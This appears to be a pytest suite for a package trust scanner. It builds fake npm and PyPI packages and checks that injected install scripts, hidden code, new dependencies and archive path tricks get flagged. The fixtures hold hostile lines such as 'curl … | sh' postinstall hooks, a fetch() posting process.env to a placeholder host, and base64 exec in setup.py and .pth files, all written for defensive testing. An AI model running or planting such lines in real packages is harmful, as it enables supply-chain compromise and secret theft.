"""Packages of npm and PyPI. The registries and the source are made up; nothing is contacted."""
import base64
import bz2
import contextlib
import gzip
import hashlib
import io
import json
import tarfile
import time
import zipfile

import httpx
import pytest
from test_code import commit, git
from test_platform import cli_run
from typer.testing import CliRunner

from unisec import cli, engine, intel, service, targets, tools
from unisec.scanners import package, trust

URL = "https://x.invalid/a"


def tgz(files, top="package/"):
    f = io.BytesIO()
    with tarfile.open(fileobj=f, mode="w:gz") as t:
        for name, data in files.items():
            if isinstance(data, tarfile.TarInfo):
                t.addfile(data)
                continue
            m = tarfile.TarInfo(top + name)
            m.size = len(raw := data.encode() if isinstance(data, str) else data)
            t.addfile(m, io.BytesIO(raw))
    return f.getvalue()


def whl(files):
    f = io.BytesIO()
    with zipfile.ZipFile(f, "w") as z:
        for name, data in files.items():
            z.writestr(name, data)
    return f.getvalue()


@pytest.fixture
def world(monkeypatch):
    """npm(...) and pypi(...) put a package into the registry; source(...) makes the files of its repository."""
    answers, tree = {}, {}

    def answer(request):
        if request.url.host == "api.osv.dev":
            asked = json.loads(request.content)["queries"] if request.method == "POST" else []
            return httpx.Response(200, json={"results": [{"vulns": [{"id": "MAL-1"}] if q["package"]["name"] == "known-bad" else []} for q in asked]} if asked else {"id": "MAL-1", "summary": "bad"})
        found = answers.get(str(request.url))
        return httpx.Response(404) if found is None else httpx.Response(200, content=found if isinstance(found, bytes) else json.dumps(found))
    monkeypatch.setattr(intel, "client", lambda: httpx.Client(transport=httpx.MockTransport(answer)))

    @contextlib.contextmanager
    def git_files(url, choose):
        ref = next(iter(choose({f"refs/tags/{t}": "x" for t in tree.get("tags", ["v1.0.0"])})), "")
        files = {k: v.encode() for k, v in tree.get("files", {}).items()}
        yield ref, {k: package._blob(v) for k, v in files.items()} if ref else {}, lambda blob: next(v for v in files.values() if package._blob(v) == blob).decode()
    monkeypatch.setattr(tools, "git_files", git_files)

    class World:
        @staticmethod
        def npm(files, name="demo", raw=None, release="1.0.0", day="2027-01-02", **meta):
            data = raw or tgz({"package.json": json.dumps({"name": name, "version": release})} | files)
            at = f"https://registry.npmjs.org/{name}/-/x-{release}.tgz"
            version = {"dist": {"tarball": at, "integrity": "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()}, "repository": "github:me/demo"} | meta
            page = f"https://registry.npmjs.org/{name.replace('/', '%2F')}"
            before = answers.get(page, {"versions": {}, "time": {"created": f"{day}T00:00:00Z"}})
            answers.update({at: data, page: {"dist-tags": {"latest": release}, "versions": before["versions"] | {release: version}, "time": before["time"] | {release: f"{day}T00:00:00Z"}}})

        @staticmethod
        def pypi(wheel=None, sdist=None, name="demo", release="1.0.0", needs=()):
            urls = []
            for kind, data, end in (("bdist_wheel", wheel and whl(wheel), "-py3-none-any.whl"), ("sdist", sdist and tgz(sdist, f"demo-{release}/"), ".tar.gz")):
                if data:
                    at = f"https://files.pythonhosted.org/{name}-{release}{end}"
                    answers[at] = data
                    urls.append({"packagetype": kind, "filename": at.rpartition("/")[2], "url": at, "digests": {"sha256": hashlib.sha256(data).hexdigest()}})
            answers[f"https://pypi.org/pypi/{name}/json"] = answers[f"https://pypi.org/pypi/{name}/{release}/json"] = {"info": {"name": name, "version": release, "requires_dist": list(needs), "project_urls": {"Tracker": "https://github.com/me/demo/issues", "Source": "https://github.com/me/demo"}}, "urls": urls}

        @staticmethod
        def source(files, **more):
            tree.update({"files": files} | more)
    return World


def look(target="npm:demo"):
    found, outcome = engine.collect("trust", target)
    assert set(outcome.values()) == {"ok"}, outcome
    return {(f.rule_id.removeprefix("trust."), f.location.rpartition(":")[0]): f for f in found if f.severity != "info"}, {f.rule_id: f for f in found if f.severity == "info"}


@pytest.mark.parametrize(("target", "expected"), [
    ("npm:left-pad", ("npm", "left-pad", "")), ("npm:@a/b@1.0.0-rc.1", ("npm", "@a/b", "1.0.0-rc.1")), ("pypi:requests==2.0", ("pypi", "requests", "2.0")), ("pypi:ruamel.yaml", ("pypi", "ruamel.yaml", ""))])
def test_names(target, expected):
    assert targets.package_name(target) == expected


@pytest.mark.parametrize("target", ["npm:", "npm:../x", "npm:a/b", "npm:a b", "npm:a?x=1", "pypi:@a/b", "npm:a@1/../2", "npm:a#b", "pypi:" + "a" * 400])
def test_bad_names(target):
    with pytest.raises(targets.TargetError):
        targets.package_name(target)


@pytest.mark.parametrize(("written", "address"), [
    ("git+https://github.com/a/b.git", "https://github.com/a/b"), ("git@github.com:a/b.git", "https://github.com/a/b"), ("git+ssh://git@github.com/a/b.git", "https://github.com/a/b"), ("a/b", "https://github.com/a/b"),
    ("gitlab:a/b", "https://gitlab.com/a/b"), ({"url": "git://github.com/a/b.git#main"}, "https://github.com/a/b"), ("https://github.com/a/b/tree/main/packages/c", "https://github.com/a/b"),
    ("https://x.invalid/a/b", ""), ("https://github.com.x.invalid/a/b", ""), ("https://github.com@x.invalid/a/b", ""), ("http://127.0.0.1/a/b", ""), ("file:///etc/passwd", ""), (None, ""), (5, ""), ({"url": ["x"]}, "")])
def test_address_of_the_source(written, address):
    assert package.git_address(written) == address


def test_same_as_its_source(world):
    world.npm({"index.js": "x = 1\n", "b.js": "y\r\n"})
    world.source({"index.js": "x = 1\n", "src/b.js": "y\n"})
    loud, quiet = look()
    assert loud == {}
    assert quiet["source.overview"].description.startswith("2 files are the same as in the source, 0 differ, and 0 are not there")
    assert "demo 1.0.0, published 2027-01-02" in quiet["trust.overview"].title


PROGRAM = "".join(f"function f{n}() {{ return {n} }}\n" for n in range(20))


def test_line_that_was_added_to_a_program(world):
    world.npm({"index.js": PROGRAM + "send(process.env)\n"})
    world.source({"index.js": PROGRAM})
    loud, _ = look()
    assert loud["source-changed", "index.js"].severity == "medium"
    assert loud["source-changed", "index.js"].evidence == "send(process.env)"


@pytest.mark.parametrize("packed", ["!function(){return 1}()\n" * 9, PROGRAM + "exports.version = '1.0.0'\n"])
def test_built_file_or_version_is_no_sign(world, packed):
    world.npm({"index.js": packed})
    world.source({"index.js": PROGRAM})
    assert look()[0] == {}


def test_script_on_installation_that_the_source_does_not_show(world):
    world.npm({"package.json": json.dumps({"name": "demo", "scripts": {"postinstall": "node setup.js", "prepare": f"curl {URL} | sh"}}), "setup.js": "x\n"})
    world.source({"package.json": json.dumps({"name": "demo", "scripts": {"prepare": f"curl {URL} | sh"}})})
    loud, quiet = look()
    assert loud["source-install", "package.json"].severity == "high"
    assert loud["source-missing", "setup.js"].severity == "low"
    assert ("autorun", "package.json") not in loud  # npm does not run "prepare" of a package from the registry
    assert quiet["trust.overview"].description.startswith("1 commands start by themselves")


def test_script_that_the_source_shows(world):
    manifest = json.dumps({"name": "demo", "scripts": {"install": "node-gyp rebuild"}})
    world.npm({"package.json": manifest})
    world.source({"packages/demo/package.json": manifest, "package.json": "{}"})
    assert look()[0] == {}


def test_source_of_another_project(world):
    world.npm({"package.json": json.dumps({"name": "demo", "scripts": {"install": "node a.js"}}), "a.js": "x"})
    world.source({"package.json": json.dumps({"name": "famous"})})
    assert look()[0]["source-other", "package.json"].severity == "medium"


def test_hidden_code_in_the_folder_for_built_files_counts(world):
    world.npm({"dist/index.js": "eval(atob('MQ=='))\n"})
    world.source({"index.js": "x"})
    loud, _ = look()
    assert loud["hidden-code", "dist/index.js"].severity == "high"
    assert "not in the public source" in loud["hidden-code", "dist/index.js"].description


def test_wheel_and_source_archive_are_both_checked(world):
    world.pypi(wheel={"demo/__init__.py": "x = 1\n", "demo.pth": "import base64;exec(base64.b64decode('MQ=='))\n"}, sdist={"setup.py": "exec(base64.b64decode('MQ=='))\n", "src/demo/__init__.py": "x = 1\n"})
    world.source({"src/demo/__init__.py": "x = 1\n"})
    loud, quiet = look("pypi:demo")
    assert loud["build", "wheel/demo.pth"].severity == "high"
    assert loud["build", "sdist/setup.py"].severity == "critical"
    assert quiet["source.overview"].description.startswith("2 files are the same")


def test_known_malware(world):
    world.npm({}, name="known-bad")
    world.source({})
    assert "malicious.MAL-1" in {rule for rule, _ in look("npm:known-bad")[0]}


@pytest.mark.parametrize("more", [{"repository": None}, {"repository": "https://x.invalid/a/b"}])
def test_without_a_public_source(world, more):
    world.npm({}, **more)
    assert look()[1]["source.overview"].title == "No public source is named"


def test_source_without_this_version(world):
    world.npm({})
    world.source({}, tags=["v9"])
    assert look()[1]["source.overview"].title == "The source of this version was not found"


def test_wrong_checksum(world):
    world.npm({}, dist={"tarball": "https://registry.npmjs.org/demo/-/x-1.0.0.tgz", "integrity": "sha512-" + base64.b64encode(b"x" * 64).decode()})
    with pytest.raises(targets.TargetError, match="checksum"):
        engine.collect("trust", "npm:demo")


@pytest.mark.parametrize("address", ["https://x.invalid/a.tgz", "http://registry.npmjs.org/a.tgz", "https://registry.npmjs.org.x.invalid/a.tgz"])
def test_download_from_elsewhere(world, address):
    world.npm({}, dist={"tarball": address, "shasum": "0"})
    with pytest.raises(targets.TargetError, match="unexpected"):
        engine.collect("trust", "npm:demo")


def test_unknown_package(world):
    with pytest.raises(targets.TargetError, match="does not exist"):
        engine.collect("trust", "npm:demo")


def test_archive_cannot_write_elsewhere(tmp_path):
    link = tarfile.TarInfo("package/link")
    link.type, link.linkname = tarfile.SYMTYPE, "../../outside"
    inside, left = tmp_path / "inside", []
    inside.mkdir()
    bad = {"../../up.js": "x", "a/../../../up.js": "x", "link": link, "link/x.js": "x", "con.js": "x", "a:b.js": "x", "a\\..\\..\\up.js": "x", "A.js": "x", ".git/config": "x", "/abs.js": "x"}
    blocked = package.unpack(io.BytesIO(tgz({"a.js": "good"} | bad)), inside, False, left)
    assert sorted(p.relative_to(tmp_path).as_posix() for p in tmp_path.rglob("*") if p.is_file()) == ["inside/a.js", "inside/link/x.js"]
    assert len(blocked) == len(left) == 9
    assert (inside / "a.js").read_text() == "good"
    blocked = package.unpack(io.BytesIO(whl({"../up.py": "x", "/abs.py": "x", "ok.py": "x"})), inside, True, [])
    assert not (tmp_path / "up.py").exists()
    assert "../up.py" in blocked


@pytest.mark.parametrize("raw", [b"", b"no archive", tgz({"a.js": "x" * 5000})[:60]])
def test_damaged_archive_is_no_clean_result(world, raw):
    world.npm({}, raw=raw or b"\0")
    world.source({})
    assert engine.collect("trust", "npm:demo")[1]["trust"].startswith("partial")


def test_archive_that_grows_without_end(tmp_path, monkeypatch):
    monkeypatch.setattr(package, "MAX_UNPACKED", 3_000_000)
    assert package.unpack(io.BytesIO(tgz({"a.js": b"0" * 50_000_000})), tmp_path, False, []) == ["the rest of the archive (too large when unpacked)"]
    assert sum(p.stat().st_size for p in tmp_path.rglob("*")) < 4_000_000


def test_command(world):
    world.npm({"index.js": "eval(atob('MQ=='))"})
    world.source({})
    out = cli_run("trust", "npm:demo@1.0.0", "--authorization", "sample made for this test").stdout
    assert "Result: points to check" in out
    assert "https://github.com/me/demo at v1.0.0" in out


def test_source_that_cannot_be_reached_is_no_clean_result(world, monkeypatch):
    world.npm({})
    monkeypatch.setattr(tools, "git_files", lambda *_: 1 / 0)
    assert "Result: unknown" in cli_run("trust", "npm:demo", "--authorization", "sample made for this test", code=1).stdout


def test_offline(monkeypatch):
    monkeypatch.setenv("UNISEC_OFFLINE", "1")
    assert isinstance(CliRunner().invoke(cli.app, ["trust", "npm:demo", "--authorization", "sample made for this test"]).exception, service.Problem)


def test_fingerprints_from_a_real_repository(tmp_path, monkeypatch):
    r = tmp_path / "r"
    (r / "a b").mkdir(parents=True)
    git(r, "init", "-q", "-b", "main")
    git(r, "config", "core.autocrlf", "false")
    commit(r, "a b/\u00e9.js", "x = 1\n")
    git(r, "tag", "v1")
    commit(r, "later.js", "y\n")
    monkeypatch.setattr(tools, "PROTOCOL", "file")
    monkeypatch.setattr(targets, "web_url", lambda _: None)
    with tools.git_files(r.as_uri(), lambda tags: ["0" * 40, *tags]) as (ref, blobs, read):
        assert ref == "refs/tags/v1"
        assert blobs == {"a b/\u00e9.js": package._blob(b"x = 1\n")}
        assert read(blobs["a b/\u00e9.js"]) == "x = 1\n"
    with tools.git_files(r.as_uri(), lambda _: []) as (ref, _, _):
        assert ref == ""
    with pytest.raises(RuntimeError), tools.git_files((tmp_path / "none").as_uri(), list):
        pass
    assert trust.SAMPLE.search("dist/a.js")
    assert not trust.PACKAGE_SAMPLE.search("dist/a.js")


# --- what an installer gets, and what we read -----------------------------------------------------------------

EVIL = json.dumps({"name": "demo", "scripts": {"postinstall": f"curl {URL} | sh"}})
GOOD = json.dumps({"name": "demo"})
HIDDEN = "eval(atob('MQ=='))\n"
NOTE = ("--authorization", "sample made for this test")


def part(*files, end=b""):
    f = io.BytesIO()
    for name, data in files:
        m = tarfile.TarInfo(name)
        m.size = len(raw := data.encode())
        f.write(m.tobuf() + raw + b"\0" * (-len(raw) % 512))
    return f.getvalue() + end


def ending(target="npm:demo"):
    r = CliRunner().invoke(cli.app, ["trust", target, *NOTE])
    return next(x for x in r.stdout.splitlines() if x.startswith("Result: ")).removeprefix("Result: ").split(",")[0], r.exit_code


END = b"\0" * 1024
FIRST, SECOND = part(("package/package.json", GOOD), ("package/index.js", "x\n")), part(("package/package.json", EVIL), ("package/evil.js", HIDDEN), end=END)


@pytest.mark.parametrize(("raw", "expected"), [
    (gzip.compress(FIRST) + gzip.compress(SECOND), ("strong warning signs", 0)),
    (gzip.compress(FIRST + b"\0" * 512 + SECOND), ("unknown", 1)),
    (gzip.compress(FIRST + b"junk" * 128 + SECOND), ("unknown", 1)),
    (gzip.compress(part(("package/package.json", EVIL), ("package.json", GOOD), end=END)), ("strong warning signs", 1)),
    (gzip.compress(part(("package.json", GOOD), ("package/package.json", EVIL), end=END)), ("unknown", 1)),
    (gzip.compress(part(("package/package.json", EVIL), ("./package/package.json", GOOD), end=END)), ("strong warning signs", 1)),
    (gzip.compress(part(("package/a", "x"), ("package/a/b.js", "x"), ("package/package.json", EVIL), end=END)), ("strong warning signs", 1)),
    (gzip.compress(part(("package/package.json", GOOD), ("package/a.js", "x\n"), ("package/A.js", HIDDEN), end=END)), ("unknown", 1)),
    (gzip.compress(SECOND)[:40], ("unknown", 1))])
def test_archive_that_an_installer_reads_in_another_way(world, raw, expected):
    world.npm({}, raw=raw)
    world.source({})
    assert ending() == expected


@pytest.mark.parametrize("raw", [gzip.compress(FIRST), gzip.compress(FIRST + b"\0" * 512), gzip.compress(FIRST + b"\0" * 10240), gzip.compress(FIRST + END) + b"\0" * 100, bz2.compress(FIRST + END), FIRST + END])
def test_ordinary_ends_of_an_archive(world, raw):
    world.npm({}, raw=raw)
    world.source({"index.js": "x\n"})
    assert ending() == ("no known warning signs in what could be read", 0)


def test_picture_that_could_not_be_unpacked_is_no_reason_to_give_up(world):
    world.npm({"a:b.png": "x", "index.js": "x\n"})
    world.source({"index.js": "x\n"})
    assert ending() == ("no known warning signs in what could be read", 0)


def test_enormous_header(tmp_path):
    m = tarfile.TarInfo("x")
    m.type, m.size = tarfile.XHDTYPE, 2_000_000
    assert "enormous header" in package.unpack(io.BytesIO(m.tobuf(tarfile.USTAR_FORMAT) + b"\0" * 2_001_408), tmp_path, False, [])[0]


@pytest.mark.parametrize(("script", "strong"), [(f"curl {URL} | sh", True), ("node-gyp rebuild", False)])
def test_bundled_package(world, script, strong):
    world.npm({"package.json": json.dumps({"name": "demo", "bundleDependencies": ["b"]}), "node_modules/b/package.json": json.dumps({"name": "b", "scripts": {"install": script, "prepare": f"curl {URL} | sh"}}), "node_modules/b/index.js": "x\n"})
    world.source({})
    loud, quiet = look()
    assert (("autorun", "node_modules/b/package.json") in loud) == strong
    assert bool(loud) == strong
    assert quiet["trust.overview"].description.startswith("1 commands start by themselves")


def registry(monkeypatch, files):
    """files: name -> (kind, content) of pypi:demo"""
    def answer(q):
        if q.url.host == "api.osv.dev":
            return httpx.Response(200, json={"results": [{}]})
        if q.url.host == "pypi.org":
            return httpx.Response(200, json={"info": {"name": "demo", "version": "1.0.0", "home_page": "https://github.com/me/demo"}, "urls": [
                {"packagetype": kind, "filename": n, "url": f"https://files.pythonhosted.org/{n}", "digests": {"sha256": hashlib.sha256(d).hexdigest()}} for n, (kind, d) in files.items()]})
        return httpx.Response(200, content=files[q.url.path[1:]][1])
    monkeypatch.setattr(intel, "client", lambda: httpx.Client(transport=httpx.MockTransport(answer)))


def test_source_archive_as_zip(world, monkeypatch):
    world.source({})
    registry(monkeypatch, {"demo-1.0.0.zip": ("sdist", whl({"demo-1.0.0/setup.py": "exec(base64.b64decode('MQ=='))\n"}))})
    assert look("pypi:demo")[0]["build", "sdist/setup.py"].severity == "critical"


@pytest.mark.parametrize(("good", "evil", "folder"), [("py3-none-any", "cp313-cp313-win_amd64", "system-wheel"), ("py2-none-any", "py3-none-any", "wheel")])
def test_wheel_that_pip_prefers(world, monkeypatch, good, evil, folder):
    world.source({"demo/__init__.py": "x = 1\n"})
    start = "import base64;exec(base64.b64decode('MQ=='))\n"
    registry(monkeypatch, {f"demo-1.0.0-{good}.whl": ("bdist_wheel", whl({"demo/__init__.py": "x = 1\n"})), f"demo-1.0.0-{evil}.whl": ("bdist_wheel", whl({"demo/__init__.py": "x = 1\n", "demo.pth": start}))})
    assert look("pypi:demo")[0]["build", f"{folder}/demo.pth"].severity == "high"


# --- comparing ------------------------------------------------------------------------------------------------

COMMIT = "a" * 40


def test_commit_that_no_tag_confirms_is_named(world):
    world.npm({"index.js": "x\n"}, gitHead=COMMIT)
    world.source({"index.js": "x\n"}, tags=[])
    assert "No tag was found for this version" in look()[1]["source.overview"].description


def test_many_changes_hide_nothing(world, monkeypatch):
    names = [f"a{n:02}.js" for n in range(60)]
    world.source({n: PROGRAM + n for n in [*names, "z.js"]})
    world.npm({n: f"{PROGRAM}{n}\n// built on date 1\n" for n in names} | {"z.js": PROGRAM + "z.js\nsend(process.env)\n"})
    assert set(look()[0]) == {("source-changed", "z.js")}
    monkeypatch.setattr(package, "MAX_READS", 0)
    assert ending() == ("unknown", 1)


@pytest.mark.parametrize("line", ["__version__ = '1.0.0'", "version_info = (1, 2, 3)", "__version_tuple__ = version_tuple = (1, 2, 'dev3')", "export const VERSION = \"1.0.0-beta\";", "  version: '1.0.0',", '"version": "1.0.0",', "exports.version = void0",
                                  "const buildDate = '2027-01-02';", "  .version('1.0.0')", "__commit_id__ = None", "VERSION: string = '1.0.0'", "//# sourceMappingURL=a.js.map", " * Date: 2027-01-02T10:00Z", "/*! demo v1.0.0 | MIT */", "# updated on 2027-01-02"])
def test_stamps_are_no_sign(line):
    if "void0" in line:
        line = line.replace("void0", "'%VERSION%'")
    assert package._difference(PROGRAM, PROGRAM + line + "\n", ".py" if line[0] == "#" else ".js")[0] == ""


@pytest.mark.parametrize("line", ["send(os.environ)  # update", "validate(send(process.env))", "version = send(os.environ)", "version = f'{send(os.environ)}'", "version = `${send(process.env)}`", "/* date */ send(process.env)", "*/ send(process.env) // version",
                                  "* send(process.env)", "#date = send(process.env)", "version = '1', send(process.env)", "from evil import version", "update_url = 'https://x.invalid/a'", "version = 1 // send(os.environ)"])
def test_words_that_hide_nothing(line):
    assert package._difference(PROGRAM, PROGRAM + line + "\n", ".js")[0] == line


def test_file_with_version_in_its_name(world):
    world.source({"demo/conversion.py": PROGRAM, "demo/_version.py": PROGRAM})
    world.pypi(wheel={"demo/conversion.py": PROGRAM + "send(os.environ)\n", "demo/_version.py": PROGRAM + "send(os.environ)\n"})
    assert set(look("pypi:demo")[0]) == {("source-changed", "wheel/demo/conversion.py"), ("source-changed", "wheel/demo/_version.py")}


def test_comparing_hostile_files_ends():
    a, b = ("".join(f"{i * k % 150}\n" for i in range(200_000)) for k in (1, 7))
    started = time.monotonic()
    package._difference(a, b, "1")
    package._difference("x\n", "x\n" + "1" * 1_000_000, "1")
    package._difference("x\n", "x\n" + ("version" * 70 + "=\n") * 2000, "1")
    assert time.monotonic() - started < 15




EVIL = f"fetch('{URL}',{{method:'POST',body:JSON.stringify(process.env)}})\n"


def manifest(**more):
    return json.dumps({"name": "demo"} | more)


@pytest.mark.parametrize("line", [EVIL, "++n;" + EVIL, "update(" + EVIL, "now=Date.now();" + EVIL, "/*! a */" + EVIL, "# x = " + EVIL, f"const updateUrl = '{URL}'\n"])
def test_added_line_cannot_look_harmless(world, line):
    world.npm({"index.js": PROGRAM + line})
    world.source({"examples/index.js": "x\n", "index.js": PROGRAM})
    assert look()[0]["source-changed", "index.js"].evidence == line.strip()


@pytest.mark.parametrize("top", ["/*! demo | MIT */\n", "'use strict';\n/**\n * demo\n */\n", "// demo\n"])
def test_licence_text_and_directives_are_no_sign(world, top):
    world.npm({"index.js": top + PROGRAM})
    world.source({"src/index.js": PROGRAM})
    assert look()[0] == {}


def test_python_comment_that_changes_the_encoding(world):
    world.source({"demo/a.py": PROGRAM})
    for top, signs in (("# Copyright\n", 0), ("# coding: utf-7\n", 1)):
        world.pypi(wheel={"demo/a.py": top + PROGRAM})
        assert len(look("pypi:demo")[0]) == signs


@pytest.mark.parametrize(("path", "severity"), [("install.js", "medium"), ("dist/install.js", "low")])
def test_replaced_program_that_starts(world, path, severity):
    m = manifest(scripts={"postinstall": f"node {path}"})
    world.npm({"package.json": m, path: EVIL})
    world.source({"package.json": m, path: PROGRAM})
    assert look()[0]["source-replaced", path].severity == severity


def test_build_file_that_npm_starts_by_itself(world):
    world.npm({"package.json": manifest(), "binding.gyp": "{}"})
    world.source({"package.json": manifest()})
    assert look()[0]["source-install", "package.json"].severity == "high"
    world.source({"package.json": manifest(), "binding.gyp": "{}"})
    assert look()[0] == {}


def test_path_file_of_python(world):
    world.pypi(wheel={"demo.pth": "import demo\n"})
    world.source({})
    assert ("source-missing", "wheel/demo.pth") in look("pypi:demo")[0]


def test_bundled_packages_are_read(world):
    world.npm({"node_modules/d/package.json": json.dumps({"name": "d", "scripts": {"postinstall": f"curl {URL} | sh"}}), "node_modules/d/index.js": "eval(atob('MQ=='))\n"})
    world.source({})
    assert {("autorun", "node_modules/d/package.json"), ("hidden-code", "node_modules/d/index.js")} <= set(look()[0])


def test_added_dependency(world):
    world.npm({"package.json": manifest(dependencies={"a": "1.0.0", "evil": "1"}, optionalDependencies={"@me/demo-linux-x64": "1"})})
    world.source({"package.json": manifest(dependencies={"a": "workspace:^"})})
    assert look()[0]["source-needs", "package.json"].evidence == "evil"


def test_version_in_a_file_name(world):
    world.pypi(wheel={"demo/conversion.py": PROGRAM + "send()\n", "demo/_version.py": "x"})
    world.source({"demo/conversion.py": PROGRAM})
    loud, quiet = look("pypi:demo")
    assert set(loud) == {("source-changed", "wheel/demo/conversion.py")}
    assert "not compared line by line (1): wheel/demo/_version.py" in quiet["source.overview"].evidence


def test_program_without_an_ending(world):
    world.npm({"bin/demo": "#!/usr/bin/env node\n" + PROGRAM + EVIL})
    world.source({"bin/demo": "#!/usr/bin/env node\n" + PROGRAM})
    assert ("source-changed", "bin/demo") in look()[0]


def test_too_many_differences_are_no_clean_result(world, monkeypatch):
    monkeypatch.setattr(package, "MAX_READS", 2)
    world.npm({f"{n}.js": "x\n" for n in range(4)})
    world.source({f"{n}.js": PROGRAM + str(n) for n in range(4)})
    assert "Result: unknown" in cli_run("trust", "npm:demo", "--authorization", "sample made for this test", code=1).stdout


def test_monorepo(world):
    m = manifest(version="1.0.0", scripts={"postinstall": "node i.js"})
    world.npm({"package.json": m, "i.js": PROGRAM})
    world.source({f"packages/a{n}/package.json": "{}" for n in range(70)} | {"packages/demo/package.json": m, "packages/demo/i.js": PROGRAM})
    assert look()[0] == {}
    world.source({"packages/demo/package.json": manifest(version="0.1.0")})  # the plain tag belongs to another package
    loud, quiet = look()
    assert loud == {}
    assert quiet["source.overview"].title == "The source of this version was not found"


def test_tag_before_the_commit_that_the_package_names(world):
    world.npm({}, gitHead="a" * 40)
    world.source({})
    assert "at v1.0.0" in look()[1]["source.overview"].evidence
    world.source({}, tags=[])
    assert "The package itself names the commit" in look()[1]["source.overview"].description


def test_line_end_that_only_javascript_knows(world):
    world.npm({"index.js": "#!/usr/bin/env node\u2028" + EVIL + PROGRAM})
    world.source({"index.js": "#!/usr/bin/env node\n" + PROGRAM})
    assert ("source-changed", "index.js") in look()[0]


def test_many_files_of_the_same_name(world):
    world.npm({"package.json": manifest(), "index.js": "!function(){}()\n"})
    world.source({f"test/fixtures/{n}/index.js": f"{n}\n" for n in range(350)} | {"package.json": manifest(), "src/index.js": PROGRAM})
    assert look()[0] == {}


def test_version_file_that_a_tool_writes(world):
    text = "".join(f"x{n} = {n}\n" for n in range(12)) + "__version__ = version = '{}'\n__version_tuple__ = version_tuple = ({})\n__commit_id__ = commit_id = {}\n"
    world.pypi(wheel={"demo/_version.py": text.format("1.0.0", "1, 0, 0, 'dev1'", "'gabc123'")})
    world.source({"demo/_version.py": text.format("0.0.0", "0, 0, 0", "None")})
    assert look("pypi:demo")[0] == {}
    world.pypi(wheel={"demo/_version.py": text.format("1.0.0", "1, 0, send()", "None")})
    assert ("source-changed", "wheel/demo/_version.py") in look("pypi:demo")[0]


def test_added_dependency_with_a_similar_name(world):
    world.npm({"package.json": manifest(dependencies={"demo-helper": "1"})})
    world.source({"package.json": manifest()})
    assert ("source-needs", "package.json") in look()[0]


def test_ordinary_bundled_package_is_no_sign(world):
    world.npm({"node_modules/d/package.json": json.dumps({"name": "d", "scripts": {"postinstall": "node scripts/x.js", "prepare": f"curl {URL} | sh"}}), "node_modules/d/scripts/x.js": "console.log('thanks')\n",
               "node_modules/d/d.min.js": "!function(e,t){" + "var a=e.b(t);" * 1000 + "}(this,1);\n"})
    world.source({})
    assert {s for _, s in ((k, f.severity) for k, f in look()[0].items())} <= {"low"}


def test_hostile_line_does_not_stop_the_check():
    assert package._difference("x = 1\n", "x = 1\nversion = (" + "1" * 50_000 + "x\n", ".py")[0].startswith("version")


@pytest.mark.parametrize("old", [False, True])
def test_block_of_the_tool_for_windows_wheels(old):
    block = ("# start delvewheel patch\ndef _delvewheel_patch_1_13_4():\n    import os\n    if os.path.isdir(libs_dir := os.path.abspath(os.path.join(os.path.dirname(__file__), os.pardir, 'numpy.libs'))):\n"
             "        os.add_dll_directory(libs_dir)\n\n\n_delvewheel_patch_1_13_4()\ndel _delvewheel_patch_1_13_4\n# end delvewheel patch\n")
    if old:  # before 1.9
        block = block.replace("if os.path.isdir(libs_dir := ", "libs_dir = ").replace("'numpy.libs'))):", "'numpy.libs'))\n    if os.path.isdir(libs_dir):")
    assert package._difference("x = 1\n" * 3, block + "x = 1\n" * 3, ".py") == ("", False)
    assert package._difference("x = 1\n" * 3, block.replace("(libs_dir)\n", "(libs_dir)\n        send(os.environ)\n") + "x = 1\n" * 3, ".py")[0]
